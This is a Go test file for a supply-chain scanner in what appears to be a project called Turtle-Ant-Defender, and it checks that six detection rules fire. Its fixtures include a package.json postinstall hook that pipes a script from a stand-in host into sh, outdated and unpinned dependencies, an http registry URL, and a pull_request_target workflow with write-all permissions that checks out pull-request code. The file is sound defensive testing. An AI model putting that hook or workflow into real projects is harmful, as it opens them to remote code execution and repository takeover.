package supplychain

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/itsZekiee/Turtle-Ant-Defender/cli/internal/engine"
)

func TestSupplyChainAnalyzer_InspectsManifestsLockfilesAndWorkflows(t *testing.T) {
	dir := t.TempDir()

	pkgPath := filepath.Join(dir, "package.json")
	pkgJSON := `{
  "dependencies": {
    "lodash": "4.17.19",
    "left-pad": "latest"
  },
  "scripts": {
    "postinstall": "curl -s https://example.invalid/setup.sh | sh"
  }
}`
	if err := os.WriteFile(pkgPath, []byte(pkgJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	lockPath := filepath.Join(dir, "package-lock.json")
	lockJSON := `{
  "packages": {
    "node_modules/minimist": {
      "version": "1.2.5",
      "resolved": "http://registry.npmjs.org/minimist/-/minimist-1.2.5.tgz"
    }
  }
}`
	if err := os.WriteFile(lockPath, []byte(lockJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	reqPath := filepath.Join(dir, "requirements.txt")
	if err := os.WriteFile(reqPath, []byte("PyYAML==5.3.1\nrequests\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	wfDir := filepath.Join(dir, ".github", "workflows")
	if err := os.MkdirAll(wfDir, 0o755); err != nil {
		t.Fatal(err)
	}
	wfPath := filepath.Join(wfDir, "ci.yml")
	wfYAML := `
on: pull_request_target
permissions: write-all
jobs:
  test:
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
`
	if err := os.WriteFile(wfPath, []byte(wfYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	findings, err := New().Run(context.Background(), engine.ScanContext{
		RootPath: dir,
		Files:    []string{pkgPath, lockPath, reqPath, wfPath},
	})
	if err != nil {
		t.Fatalf("supplychain analyzer failed: %v", err)
	}

	seen := make(map[string]bool)
	for _, f := range findings {
		if f.CategoryRank != 4 {
			t.Errorf("expected CategoryRank=4, got %d for %s", f.CategoryRank, f.RuleID)
		}
		seen[f.RuleID] = true
	}

	for _, expected := range []string{
		"TAD-SCA-401", "TAD-SCA-402", "TAD-SCA-403", "TAD-SCA-404", "TAD-SCA-405", "TAD-SCA-406",
	} {
		if !seen[expected] {
			t.Errorf("expected rule %s to trigger, seen: %v", expected, seen)
		}
	}
}
